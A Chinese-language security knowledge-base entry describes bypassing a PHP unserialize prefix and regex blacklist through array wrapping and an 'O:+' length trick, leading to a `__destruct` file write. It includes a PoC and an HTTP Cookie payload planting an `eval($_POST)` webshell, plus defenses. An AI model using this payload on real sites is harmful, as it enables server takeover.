---
id: web-php-deserialization-array-wrap-o-plus-blacklist-bypass-webshell
title: unserialize 前只查 substr($data,0,2)!=='O:' 与 O:\d:/ 黑名单：a:1:{i:0;O:+8:"类"} 数组包裹 + 长度加号绕过，__destruct 写 webshell
type: scenario
domain: web
path: web/php/deserialization
technique: unserialize-o-prefix-blacklist-array-wrap-plus-length-bypass
tags:
- php
- deserialization
- unserialize
- blacklist-bypass
- array-wrap
- destruct
- file-write
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1185
  verified_at: '2026-12-13T19:55:41+08:00'
  notes: 已对照原文与图片核对数组包裹与 O:+ 长度绕过及 __destruct 写文件；未实测反序列化
url: /docs/web/php/deserialization/web-php-deserialization-array-wrap-o-plus-blacklist-bypass-webshell/
draft: false
kb_aliases:
- 反序列化黑名单绕过
- 数组包裹对象绕过
- O:+ 长度加号
- substr 前缀检查绕过
- __destruct 写文件 getshell
---

## 一句话结论

代码在 `unserialize($data)` 前用 `substr($data,0,2) !== 'O:' && !preg_match('/O:\d:\//',$data)` 拦截对象序列化串，但两个检查都不严密：把对象包进数组（`a:1:{i:0;O:...}`）可让首字符不是 `O`，在类名长度前加 `+`（`O:+8:"Template"`）可让 `O:\d:` 正则不匹配。反序列化出的对象在 `__destruct` 中执行 `file_put_contents($cacheFile,$template)`，攻击者控制属性即可写入 webshell。

## 原理

- 第一个检查只取前两个字节：数组形式的序列化串 `a:1:{i:0;O:8:"Template":...}` 开头是 `a:`，直接绕过；对象仍会被完整反序列化。
- 第二个正则 `O:\d:/` 的意图是匹配 `O:<数字>:` 后跟 `/` 的形态，但标准对象串是 `O:8:"类名"`，`:` 后是 `"`，本就不匹配；即便按其意图，PHP 也接受 `O:+8:"类名"` 这种带正号的长度写法，`\d` 不匹配 `+`。
- 反序列化完成后对象属性恢复为攻击者指定的值（`cacheFile=/var/www/html/shell.php`、`template=<?php eval($_POST[x]);?>` 等）。
- 对象在脚本结束/引用释放时触发 `__destruct`，析构函数执行 `createCache()` → `file_put_contents($this->cacheFile, $this->template)`，写入任意路径与内容；若类还有默认执行 `createCache` 的逻辑，则无需额外调用。
- 过滤的位置在 `unserialize` 之前、且只看字符串表层，属于典型的「黑名单形式匹配」失效。

## 触发条件

- 用户可控数据进入 `unserialize`，且危险操作在 `__destruct`/`__wakeup` 等魔术方法中。
- 前置过滤只做前缀/正则表层判断，允许数组包裹或变体写法。
- 攻击者可控制目标类的属性值（属性名与类型匹配），写入路径可位于 web 目录且可写。

## 利用步骤

1. 构造对象并 `serialize` 成数组：`Array($obj)` → `a:1:{i:0;O:8:"Template":...}`。
2. 把类名长度前加 `+`：`O:+8:"Template"`（JSON/URL 传输时按需编码）。
3. 通过 Cookie/参数提交，绕过 `substr` 与正则检查。
4. 请求结束后析构写出文件；访问/连接 webshell 验证。

## PoC

```php
class Template {
  public $cacheFile = './shell.php';
  public $template  = '<?php eval($_POST[xx]); ?>';
}
$payload = serialize(Array(new Template()));
// a:1:{i:0;O:8:"Template":2:{s:9:"cacheFile";s:11:"./shell.php";s:8:"template";s:26:"<?php eval($_POST[xx]); ?>";}}
// 手工把 O:8 改为 O:+8 绕过正则
```

```http
GET / HTTP/1.1
Host: target
Cookie: data=a:1:{i:0;O:+8:"Template":2:{s:9:"cacheFile";s:11:"./shell.php";s:8:"template";s:26:"<?php eval($_POST[xx]); ?>";}}
```

## 变体与关联

- 变体：`C:`/`O:+`、数组/嵌套数组、`__PHP_Incomplete_Class` 等；黑名单只查 `O:` 时可尝试 `O :`（PHP 7.4 兼容空格）等解析变体。
- 关联：反序列化前置黑名单数组绕过卡、`allowed_classes` 缺失、`__destruct` 写文件 POP。
- 边界：使用 `unserialize($data, ['allowed_classes'=>...])` 或只接受 JSON 时失效；写入路径不可写时失效。

## 检测与防御

- 检测：请求体出现 `a:1:{`、`O:+`、`O :` 等变体序列化串；`__destruct` 中写文件的行为。
- 防御：禁止对不可信数据 `unserialize`；必须使用时设置 `allowed_classes` 白名单；不要依赖字符串黑名单判断序列化类型，应完整解析并校验结构。
